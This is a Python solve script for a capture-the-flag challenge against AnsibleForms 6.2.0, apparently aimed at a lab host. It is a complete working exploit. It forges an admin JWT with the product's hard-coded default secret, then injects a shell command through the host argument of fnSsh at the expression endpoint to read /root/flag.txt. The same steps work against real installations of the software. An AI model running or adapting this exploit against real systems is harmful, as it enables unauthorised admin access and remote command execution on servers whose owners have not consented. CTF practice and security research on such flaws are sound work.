#!/usr/bin/env python3
# Internal Ops Panel (AnsibleForms 6.2.0) - solve script
# Usage: python3 "Internal Ops Panel.py" http://52.64.166.37:20073
# Stdlib only. Step 1 forges an admin JWT with the hard-coded default secret.
# Step 2 abuses the expression endpoint -> fnSsh shell injection -> read flag.
import base64, hashlib, hmac, json, re, sys, time
import urllib.request, urllib.error

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://52.64.166.37:20073"
DEFAULT_SECRET = "j6fz%Q9S2YJC?x|u"  # server/config/auth.config.js fallback
FLAG_RE = re.compile(r"BYPASS\{[^}]+\}")


def b64url(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def forge_admin_jwt() -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {
        "user": {
            "username": "administrator",
            "type": "local",
            "roles": ["public", "admin"],
        },
        "access": True,
        "iss": "ansibleforms",
        "exp": int(time.time()) + 3600,
    }
    signing_input = (
        b64url(json.dumps(header, separators=(",", ":")).encode())
        + b"."
        + b64url(json.dumps(payload, separators=(",", ":")).encode())
    )
    sig = hmac.new(DEFAULT_SECRET.encode(), signing_input, hashlib.sha256).digest()
    return (signing_input + b"." + b64url(sig)).decode()


def post_json(path: str, body: dict, token: str):
    req = urllib.request.Request(
        BASE + path,
        data=json.dumps(body).encode(),
        headers={
            "Content-Type": "application/json",
            "Authorization": "Bearer " + token,
        },
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main() -> int:
    token = forge_admin_jwt()
    print("[1] forged admin JWT (default secret):", token[:40] + "...")

    try:
        # Sanity check: admin profile must answer with the forged token.
        req = urllib.request.Request(
            BASE + "/api/v2/profile", headers={"Authorization": "Bearer " + token}
        )
        try:
            with urllib.request.urlopen(req, timeout=30) as r:
                print("[2] /api/v2/profile ->", r.status, r.read()[:80])
        except urllib.error.HTTPError as e:
            print("[2] /api/v2/profile ->", e.code, "(forgery rejected)")
            return 1

        # Shell metacharacters in the 'host' argument of fnSsh break out of ssh.
        # '#' comments out the rest of the built command line.
        payload = 'fn.fnSsh("x","localhost;cat /root/flag.txt;true #","y")'
        status, body = post_json("/api/v2/expression", {"expression": payload}, token)
        print("[3] /api/v2/expression ->", status)
    except urllib.error.URLError as e:
        print("target unreachable:", e.reason)
        return 2

    m = FLAG_RE.search(body)
    if m:
        print("FLAG:", m.group(0))
        return 0
    print("no flag in response:", body[:300])
    return 1


if __name__ == "__main__":
    sys.exit(main())
